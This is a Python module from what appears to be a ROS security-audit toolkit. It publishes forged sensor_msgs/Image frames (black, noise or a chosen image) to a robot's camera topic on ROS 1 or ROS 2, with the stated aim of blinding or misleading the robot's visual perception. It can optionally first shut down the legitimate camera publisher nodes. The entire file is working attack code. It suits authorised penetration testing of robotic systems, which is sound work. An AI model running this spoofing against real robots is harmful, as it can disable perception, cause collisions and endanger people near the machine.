"""ros_camera_spoof: publish fake image frames to a camera topic to blind or mislead the robot's visual perception.

Builds a `sensor_msgs/Image` with the requested size/encoding and publishes at about 10 Hz for `duration_seconds`. Confirm an effect only when subscribers are connected (someone is consuming the fake image); otherwise the topic is writable, but impact is not claimed.

Modes (`attack_mode`):
  - black     → fully black frame (blindness).
  - noise     → random noise (degrades detection/tracking).
  - image_b64 → a user-provided base64 frame (targeted spoofing).

Shared module (`ROS_VERSION="any"`): choose the rclpy/rospy branch through params.ros_version using lazy imports."""
from __future__ import annotations

import base64
import os
import time

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    suppress_ros1_publishers,
    suppress_ros2_publishers,
)

_MODES = {"black", "noise", "image_b64"}


class RosCameraSpoofModule(AttackModule):
    MODULE_NAME = "ros_camera_spoof"
    ROS_VERSION = "any"
    PHASE = "exploit"
    DEFAULT_DURATION = 10
    DESCRIPTION = "Publish fake frames (black/noise/custom) on a camera topic — blinds visual perception."
    REQUIRED_PARAMS = ["topic"]
    OPTIONAL_PARAMS = ["attack_mode", "width", "height", "encoding", "image_b64", "duration_seconds", "suppress_legit_publisher"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.topic:
            raise ValueError("Required parameter 'topic' (camera topic, e.g. /camera/image_raw)")
        if params.attack_mode and params.attack_mode not in _MODES:
            raise ValueError(f"attack_mode must be one of {sorted(_MODES)}")
        if (params.attack_mode == "image_b64") and not params.image_b64:
            raise ValueError("image_b64 mode requires the image_b64 parameter")

    def _frame(self, params: TargetParams):
        """Return (width, height, encoding, step, data_bytes, mode)."""
        w = int(params.width or 640)
        h = int(params.height or 480)
        enc = params.encoding or "bgr8"
        channels = 1 if enc in ("mono8", "8UC1") else 3
        step = w * channels
        size = step * h
        mode = params.attack_mode or "black"
        if mode == "image_b64" and params.image_b64:
            data = base64.b64decode(params.image_b64)
        elif mode == "noise":
            data = os.urandom(size)
        else:
            data = bytes(size)  # negro
        return w, h, enc, step, data, mode

    def run(self, params: TargetParams) -> AuditReportSchema:
        if params.ros_version == "1":
            return self._run_ros1(params)
        return self._run_ros2(params)

    def _result(self, params: TargetParams, mode: str, count: int, max_subs: int, suppress_results: dict | None = None) -> AuditReportSchema:
        effect = max_subs > 0
        if effect:
            suppressed_ok = [n for n, r in (suppress_results or {}).items() if r == "ok"]
            suppress_note = f" Legitimate publisher(s) silenced before injection: {', '.join(suppressed_ok)}." if suppressed_ok else ""
            finding = Finding(
                title=f"Camera subscriber detected on {params.topic} (receipt unverified)",
                description=(
                    f"Published {count} fake frames (mode {mode}) on {params.topic} without "
                    f"authentication and {max_subs} connected subscriber(s) were detected. This does not "
                    f"confirm receipt or a change in the robot's perception.{suppress_note}"
                ),
                evidence=f"mode={mode} · frames={count} · max_subscribers={max_subs}",
                severity=Severity.HIGH, confidence="likely",
            )
        else:
            finding = Finding(
                title=f"No subscribers detected on camera topic: {params.topic}",
                description=(
                    f"Attempted to publish {count} frames on {params.topic}, but no subscribers were observed. "
                    "This does not demonstrate that the remote robot accepts the messages."
                ),
                evidence=f"mode={mode} · frames={count} · max_subscribers=0",
                severity=Severity.LOW, confidence="potential",
            )
        raw_output = None
        if suppress_results is not None:
            import json
            raw_output = json.dumps({"suppress_legit_publisher": True, "suppress_results": suppress_results}, indent=2)
        return AuditReportSchema(
            session_id=params.audit_session_id, module_name=self.MODULE_NAME,
            severity=finding.severity,
            summary=f"Camera spoof {mode} on {params.topic}: {count} frames, {max_subs} subscriber(s)",
            findings=[finding], raw_output=raw_output, success=True,
        )

    # ── ROS 1 ────────────────────────────────────────────────────────────────
    def _run_ros1(self, params: TargetParams) -> AuditReportSchema:
        import rospy
        from sensor_msgs.msg import Image

        os.environ["ROS_MASTER_URI"] = params.master_uri or f"http://{params.target_ip}:11311"
        if params.force_host_mapping:
            from modules.ros1_recon import _apply_host_mapping
            _apply_host_mapping(params.force_host_mapping)

        w, h, enc, step, data, mode = self._frame(params)
        self.log.info(f"Camera spoof '{mode}' on {params.topic} ({w}x{h} {enc})")

        suppress_results = None
        if params.suppress_legit_publisher:
            self.log.warning(f"Silencing legitimate publisher(s) on {params.topic} before injection (opt-in)")
            suppress_results = suppress_ros1_publishers(params.master_uri or f"http://{params.target_ip}:11311", [params.topic])
            for node, outcome in suppress_results.items():
                self.log.info(f"suppress: shutdown('{node}') → {outcome}")

        rospy.init_node("rosario_camera_spoof", anonymous=True)
        pub = rospy.Publisher(params.topic, Image, queue_size=2)
        time.sleep(1.0)

        count, max_subs = 0, 0
        end = time.time() + params.duration_seconds
        while time.time() < end:
            msg = Image()
            msg.header.stamp = rospy.Time.now()
            msg.header.frame_id = "camera"
            msg.height, msg.width, msg.encoding = h, w, enc
            msg.is_bigendian, msg.step, msg.data = 0, step, data
            pub.publish(msg)
            count += 1
            max_subs = max(max_subs, pub.get_num_connections())
            time.sleep(0.1)
        rospy.signal_shutdown("camera spoof complete")
        return self._result(params, mode, count, max_subs, suppress_results)

    # ── ROS 2 ────────────────────────────────────────────────────────────────
    def _run_ros2(self, params: TargetParams) -> AuditReportSchema:
        import rclpy
        from sensor_msgs.msg import Image
        from array import array

        os.environ["ROS_DOMAIN_ID"] = str(int(params.ros_domain_id))
        w, h, enc, step, data, mode = self._frame(params)
        self.log.info(f"Camera spoof '{mode}' on {params.topic} ({w}x{h} {enc}, domain {params.ros_domain_id})")

        suppress_results = None
        if params.suppress_legit_publisher:
            self.log.warning(f"Silencing legitimate publisher(s) on {params.topic} before injection (opt-in)")
            env = {**os.environ, "ROS_DOMAIN_ID": str(int(params.ros_domain_id))}
            suppress_results = suppress_ros2_publishers([params.topic], env)
            for node, outcome in suppress_results.items():
                self.log.info(f"suppress: {node} → {outcome}")

        rclpy.init()
        node = rclpy.create_node("rosario_camera_spoof")
        try:
            pub = node.create_publisher(Image, params.topic, 2)
            time.sleep(1.0)
            arr = array("B", data)
            count, max_subs = 0, 0
            end = time.time() + params.duration_seconds
            while time.time() < end:
                msg = Image()
                msg.header.frame_id = "camera"
                msg.height, msg.width, msg.encoding = h, w, enc
                msg.is_bigendian, msg.step, msg.data = 0, step, arr
                pub.publish(msg)
                count += 1
                max_subs = max(max_subs, node.count_subscribers(params.topic))
                rclpy.spin_once(node, timeout_sec=0)
                time.sleep(0.1)
            return self._result(params, mode, count, max_subs, suppress_results)
        finally:
            try:
                node.destroy_node()
            except Exception:
                pass
            try:
                rclpy.shutdown()
            except Exception:
                pass
